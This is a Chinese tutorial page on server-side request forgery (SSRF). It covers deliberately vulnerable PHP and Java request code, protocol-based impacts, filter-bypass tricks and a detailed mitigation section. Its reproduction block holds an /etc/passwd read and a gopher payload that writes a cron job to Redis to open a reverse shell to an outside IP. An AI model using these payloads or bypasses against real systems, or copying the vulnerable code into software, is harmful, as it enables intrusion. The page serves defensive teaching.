---
slug: /ssrf
title: SSRF 服务端请求伪造
icon: globe-icon
sidebar_position: 15
description: 说明服务端请求伪造的风险，区分云元数据可达性与身份授权，并从请求目标、实际连接和出口策略验证防护。
---

## 漏洞介绍

**SSRF 的核心危害在于借助服务器自身发起请求的能力，将外部请求转发至内网，使攻击者得以穿透防火墙探测或攻击原本不可达的内网服务。** 请求服务若同时支持多种协议，危害会进一步扩大，涵盖文件读取、内网服务攻击乃至命令执行。

> SSRF(Server-side Request Forge, 服务端请求伪造)，攻击者能让服务端发起构造的指定请求链接而造成的漏洞。

### 漏洞例子

我们先通过一个具体的例子来认识该漏洞。

**有一个“网页翻译”服务，正常情况下我们填入网址就会将网址对应的网站翻译成我们想要的语言。**

![](/media/SSRF/ssrf_01.webp)

**那如果我们填写“网页翻译”服务自己的IP会怎么样呢？填入`http://127.0.0.1:80`后，发现它翻译了自己内容。**

![](/media/SSRF/ssrf_02.webp)

**既然能翻译自己的IP，假设这个“网页翻译”服务是部署在一个内网服务器集群里面，那填入其它服务器的内网IP不就可以获取内网的内容了？**

我们知道内网IP一般分为几个开头的段：`10`、`172`、`192`、`127`，根据这个规律我们可以尝试遍历所有内网IP来探测内网服务。

如果被探测的服务是开启的，我们能看到对应服务的返回内容。如果被探测的服务是关闭的或IP没有使用，那请求将会一直保持连接中直到超时。所以我们可以**根据探测的耗时来判断被探测服务是否存在** 。

![](/media/SSRF/ssrf_03.webp)

除了获取远程HTTP的URL内容外，有没有可能获取本地内容呢？

我们知道用**浏览器打开一个本地的文件的时候，浏览器地址栏里面会显示`file:///`这种链接。**

那如果我们构造一个`file`协议的URL，是不是可以获取服务器上的文件内容了？我们来试试：

![](/media/SSRF/ssrf_04.webp)

还真的可以，那这背后的原理是什么呢？

为了更加深入的了解，我们先想想网页翻译服务背后的代码逻辑是怎么样的。

<!-- truncate -->

## 漏洞代码

既然能翻译其它网站的内容，那肯定会去爬取其它网站的内容，那就得有一个请求服务（`Request Service`）用来获取远程内容。我们简化下代码逻辑，看看最简单的获取远程内容的服务是如何实现的？

```mermaid
flowchart TD
  input["用户可控 URL"] --> app["网页翻译等业务入口"]
  app --> request["服务端 Request Service"]
  request --> target["按 URL 访问目标服务或文件"]
```

### PHP例子

PHP语言里有三个常用的请求服务（`Request Service`）的方法：`file_get_contents`、`cURL`以及`fsockopen`。

#### example1： file_get_contents

```php
/**
 * Request service(Base file_get_contents)
 *
 * @author Feei <feei@feei.cn>
 * @link   https://feei.cn/ssrf
 */
$url = $_GET['url'];
echo file_get_contents($url);
```

#### example2： cURL

```php
/**
 * Request service(Base cURL)
 *
 * @author Feei <feei@feei.cn>
 * @link   https://feei.cn/ssrf
 */
function curl($url){  
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_HEADER, 0);
    curl_exec($ch);
    curl_close($ch);
}

$url = $_GET['url'];
curl($url);
```

#### example3： fsockopen

```php
/**
 * Request service(Base fsockopen)
 *
 * @author Feei <feei@feei.cn>
 * @link   https://feei.cn/ssrf
 */
function request($host,$port,$link)
{
    $fp = fsockopen($host, $port, $err_no, $err_str, 30);
    $out = "GET $link HTTP/1.1\r\n";
    $out .= "Host: $host\r\n";
    $out .= "Connection: Close\r\n\r\n";
    $out .= "\r\n";
    fwrite($fp, $out);
    $contents='';
    while (!feof($fp)) {
        $contents.= fgets($fp, 1024);
    }
    fclose($fp);
    return $contents;
}
echo request($_GET['host'], $_GET['port'], $_GET['url']);
```

### Java例子

Java里面最常用的请求服务（`Request Service`）的方法：`new URL`

#### example1： URL

<details>
<summary>查看完整 Java URL 请求示例</summary>

```java title="Java URL 请求服务示例"
/**
 * Request service(Base fsockopen)
 *
 * @author Feei <feei@feei.cn>
 * @link   https://feei.cn/ssrf
 */
import org.springframework.boot.*;
import org.springframework.boot.autoconfigure.*;
import org.springframework.stereotype.*;
import org.springframework.web.bind.annotation.*;

import java.io.InputStream;
import java.io.OutputStream;
import com.google.common.io.Files;
import org.apache.commons.lang.StringUtils;

import java.net.URL;
import javax.servlet.http.HttpServletResponse;
import javax.servlet.http.HttpServletRequest;
import java.io.IOException;

@Controller
@EnableAutoConfiguration
public class SSRFController {

    @RequestMapping("/ssrf")
    @ResponseBody
    public void downLoadImg(HttpServletRequest request, HttpServletResponse response) throws IOException{
        try {
            String url = request.getParameter("url");
            if (StringUtils.isBlank(url)) {
                throw new IllegalArgumentException("url异常");
            }
            downLoadImg(response, url);
        }catch (Exception e) {
            throw new IllegalArgumentException("异常");
        }
    }
    private void downLoadImg (HttpServletResponse response, String url) throws IOException {
        InputStream inputStream = null;
        OutputStream outputStream = null;
        try {
            String downLoadImgFileName = Files.getNameWithoutExtension(url) + "." +Files.getFileExtension(url);
            response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);

            URL u;
            int length;
            byte[] bytes = new byte[1024];
            u = new URL(url);
            inputStream = u.openStream();
            outputStream = response.getOutputStream();
            while ((length = inputStream.read(bytes)) > 0) {
                outputStream.write(bytes, 0, length);
            }

        }catch (Exception e) {
            e.printStackTrace();
        }finally {
            if (inputStream != null) {
                inputStream.close();
            }
            if (outputStream != null) {
                outputStream.close();
            }

        }
    }

    public static void main(String[] args) throws Exception {
        SpringApplication.run(SecController.class, args);
    }
}
```

</details>

了解了“网页翻译”服务背后的代码逻辑之后，那我们可以猜测开篇的例子是因为请求服务（`Request Service`）最起码就支持`HTTP[S]`和`file`协议，我们再跟进去看看还支持哪些协议呢？

## 漏洞复现

### 漏洞原理

**请求服务（`Request Service`）支持`HTTP[S]`协议，并且同时也默认支持了其它协议。**

这也就导致了最开始例子中的情况，我们填入的一个`file`协议的链接，他就按照`file`协议去读取了对应文件的内容。

既然支持`HTTP[S]`和`file`协议，那是否还支持其它的协议呢？我们来一探究竟：

我们先看看PHP的cURL方法，我们知道PHP的`cURL`模块是基于服务器的`curl`，通过查看`curl`的版本信息，我们可以看到`curl`默认支持的协议有哪些：

```bash
$ curl -V
curl 7.47.1 (x86_64-apple-darwin15.3.0) libcurl/7.47.1 OpenSSL/1.0.2h zlib/1.2.8
Protocols: dict file ftp ftps gopher http https imap imaps pop3 pop3s rtsp smb smbs smtp smtps telnet tftp
Features: IPv6 Largefile NTLM NTLM_WB SSL libz TLS-SRP UnixSockets
```

我们看到，它支持的协议非常多：`dict file ftp ftps gopher http https imap imaps pop3 pop3s rtsp smb smbs smtp smtps telnet tftp`，那我们可以根据这些协议想想看都能干什么呢？

### 攻击复现

我们将”漏洞代码“部署到本机后，我们来测试下几种协议在本机的复现情况：

```bash
# HTTP协议：构造一个探测请求，以请求的响应时间来判断某个IP的端口是否开启状态
curl http://127.0.0.1/ssrf_01?url=http://10.11.12.13:80

# FILE协议：构造一个探测请求，读取任意文件
curl http://127.0.0.1/ssrf_01?url=file:///etc/passwd

# GOPHER协议：构造一个攻击请求，写入cron到某台内网Redis服务器，反弹SHELL得到服务器权限
curl -vvv 'http://127.0.0.1/ssrf_01?url=http://feei.cn/302.php?s=gopher&i=127.0.0.1&p=6389&query=_*1%0d%0a$8%0d%0aflushall%0d%0a*3%0d%0a$3%0d%0aset%0d%0a$1%0d%0a1%0d%0a$64%0d%0a%0d%0  
a%0a%0a*/1%20*%20*%20*%20*%20bash%20-i%20>&%20/dev/tcp/103.21.140.84/6789%200>&1%0a%0a%0a%0a%0a%0d%0a%0d%0a%0d%0a*4%0d  
%0a$6%0d%0aconfig%0d%0a$3%0d%0aset%0d%0a$3%0d%0adir%0d%0a$16%0d%0a/var/spool/cron/%0d%0a*4%0d%0a$6%0d%0aconfig%0d%0a$3
%0d%0aset%0d%0a$10%0d%0adbfilename%0d%0a$4%0d%0aroot%0d%0a*1%0d%0a$4%0d%0asave%0d%0aquit%0d%0a'
```

## 漏洞危害

请求服务（`Request Service`）支持的不同协议能达到不同等级的危害，我们来分析下看看到底能达到哪些危害呢？

**HTTP/HTTPS 协议**

**能发起 `HTTP[S]` 请求意味着可以对内网所有 Web 服务发起完整的漏洞探测。**

- 网络服务探测
- ShellShock命令执行
- JBOSS远程Invoker war命令执行
- Java调试接口命令执行
- axis2-admin部署Server命令执行
- Jenkins Scripts接口命令执行
- Confluence SSRF
- Struts2一堆命令执行
- counchdb WEB API远程命令执行
- mongodb SSRF
- docker API远程命令执行
- php_fpm/fastcgi 命令执行
- tomcat命令执行
- Elasticsearch引擎Groovy脚本命令执行
- WebDav PUT上传任意文件
- WebSphere Admin可部署war间接命令执行
- Apache Hadoop远程命令执行
- zentoPMS远程命令执行
- HFS远程命令执行
- glassfish任意文件读取和war文件部署间接命令执行

**file 协议**

**`file` 协议可直接读取服务器上任意文件内容，无需任何网络请求。**

- 读取服务器上任意文件内容

**dict 协议**

**`dict` 协议可以向内网服务发送任意字典查询命令，常被用于操作 Redis 等服务。**

- 可以用来操作内网Redis等服务

**ftp、ftps**

**FTP 类协议支持匿名访问探测和凭据爆破。**

- FTP匿名访问、爆破

**tftp**

**`tftp` 基于 UDP，可以绕过部分仅过滤 TCP 协议的访问控制。**

- UDP协议扩展

**imap/imaps/pop3/pop3s/smtp/smtps**

**邮件相关协议可用于爆破内网邮件服务的用户名和密码。**

- 爆破邮件用户名密码

**telnet**

**`telnet` 支持对 SSH/Telnet 服务的匿名访问探测及爆破。**

- SSH/Telnet匿名访问及爆破

**smb/smbs**

**SMB 协议可用于探测内网文件共享服务的匿名访问情况及凭据爆破。**

- SMB匿名访问及爆破

**gopher 协议**

**`gopher` 是 SSRF 中危害最大的协议，能将任意数据流一次性发出，可对内网所有服务发起各类漏洞利用。**

- 这个就是万金油协议了，什么都能干。能够将所有操作转成数据流，并将数据流一次发出去。所以可以用来探测内网的所有服务的所有漏洞。

## 云环境 SSRF

调查云上服务的异常请求时，先把三个问题分开。服务能否访问实例元数据？实例是否关联工作负载身份，相关请求是否满足元数据服务的访问条件？这一身份对哪些资源有权限？第一项成立，仍不足以认定云账号已经失陷。

以 EC2 为例，检查实例是否确实需要元数据服务。不需要时关闭端点，需要时按 [AWS 的实例元数据配置说明](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html)要求使用 IMDSv2，并核对应用兼容性。还要收紧实例角色授权，结合资源策略和审计日志判断实际访问范围。其他云平台应按各自的身份与元数据服务配置核验。

## 绕过技巧

**针对 SSRF 修复方案的绕过思路都来自同一个根源：校验逻辑和实际请求逻辑对同一个 URL 的解析结果不一致。** 修复方案通常在应用层做字符串匹配或正则拦截，而底层 HTTP 库往往以不同规则解析同一 URL，这个差异空间就是绕过的来源。

**IP 进制变换是最简单的绕过方式，利用的是过滤逻辑只检查点分十进制格式而底层网络栈接受多种格式的差异。** `127.0.0.1` 可等价表示为：

- 十进制整数：`2130706433`（`http://2130706433/`）
- 十六进制：`0x7f000001`（`http://0x7f000001/`）
- 八进制：`0177.0.0.1`
- 混合格式：`127.0.1`（省略第三段，部分系统自动补零）
- IPv6 回环：`http://[::1]/`、`http://[0:0:0:0:0:ffff:127.0.0.1]/`

**URL 解析差异绕过利用的是不同组件对同一 URL 字符串的解析边界不同。** 常见手法包括：

- `@` 符号：`http://expected.com@192.168.1.1/` — 部分校验逻辑误将 `@` 前的部分识别为 host，而实际请求发往 `@` 后的地址
- 反斜杠：`http://192.168.1.1\@expected.com` — WHATWG URL 标准将反斜杠等同于正斜杠，与 RFC3986 解析结果不同
- URL 片段：`http://192.168.1.1#expected.com` — 锚点后内容不参与请求，但可迷惑简单的字符串包含检查
- 双重 URL 编码：将 `.` 编码为 `%2e`，再编码为 `%252e`，部分校验只解码一层

**DNS 重绑定（DNS Rebinding）是能绕过域名白名单的高级技巧，利用的是校验时间和使用时间之间的竞态窗口。** 攻击者注册一个域名，初始 TTL 极短（几秒），首次 DNS 解析返回合法的公网 IP 通过白名单校验，随后立即将 DNS 记录改为 `127.0.0.1` 或内网地址。应用完成校验后再发起实际 HTTP 请求时，DNS 已重新解析到内网地址，校验结果被绕过。工具 [Singularity of Origin](https://github.com/nccgroup/singularity) 可自动化完成此攻击。防御 DNS 重绑定需在解析 IP 后对 IP 本身再做一次内网地址检查，而不能仅凭域名通过白名单。

**跳转绕过针对的是允许 HTTP 重定向的场景。** 攻击者先搭建一个在白名单域名上的服务，让其返回 `302` 跳转到内网地址；若应用跟随重定向，则绕过了原有的域名校验。修复方式是在跟随跳转后对最终目标地址再次校验，或完全关闭跟随跳转。

## 修复方案

若服务只需从固定合作方取回资料，客户端只提交资料编号。由服务端维护合作方与目标地址的对应关系，避免把选择网络目的地的权限交给调用者。合作方未登记或配置已过期时，暂停这次取回任务并通知负责人，不能退回到使用调用者传入的地址。在测试环境用模拟合作方核对请求记录，确认无效编号被拒绝时没有发生对外连接。

确实需要读取外部 URL 时，按[OWASP 的服务端请求防护建议](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)同时约束应用和网络出口。

1. 统一解析地址，明确允许的协议、主机和端口。核对全部 IPv4、IPv6 解析结果，拒绝私网、回环、链路本地及其他未获授权的地址。解析失败或结果混有不允许的地址时，终止请求。
2. 由受控连接器把实际连接绑定到已通过检查的地址，TLS 仍按原主机名校验证书。先单独解析一次，再让客户端按域名重新解析，检查结果就无法约束实际目的地。使用代理时，由最终建立连接的代理执行同样的限制。
3. 默认关闭自动重定向。业务必须跟随时，每一跳重新校验目的地和连接，限制跳数。出口防火墙独立限制访问范围，应用配置出错时也不能访问内部管理服务。
4. 在隔离的测试环境使用模拟解析器和测试服务，分别覆盖允许地址、混合地址、地址变化和跨域跳转。对照策略日志与实际连接记录，确认允许的请求能完成，被拒绝的目标没有收到连接。

## 漏洞场景

了解了漏洞的原理后，我们知道所有**能发起请求的地方都可能会存在SSRF漏洞** ，我们可以根据“漏洞代码”中的常见方法对项目进行自查。以下列举一些最容易出现本漏洞的场景：

- 能填写链接的地方
- 业务场景
  - 从URL上传图片
  - 订阅RSS
  - 爬虫
  - 预览
  - 离线下载
- 数据库内置功能
  - Oracle
  - MongoDB
  - MSSQL
  - Postgres
  - CouchDB
- 邮箱服务器收取其他邮箱邮件
  - POP3/IMAP/SMTP
- 文件处理、编码处理、属性处理
  - FFmpeg
  - ImageMagick
  - Docx
  - PDF
  - XML

**参考**

- cURL技术手册 –[https://curl.haxx.se/libcurl/c/CURLOPT_FOLLOWLOCATION.html](https://curl.haxx.se/libcurl/c/CURLOPT_FOLLOWLOCATION.html)
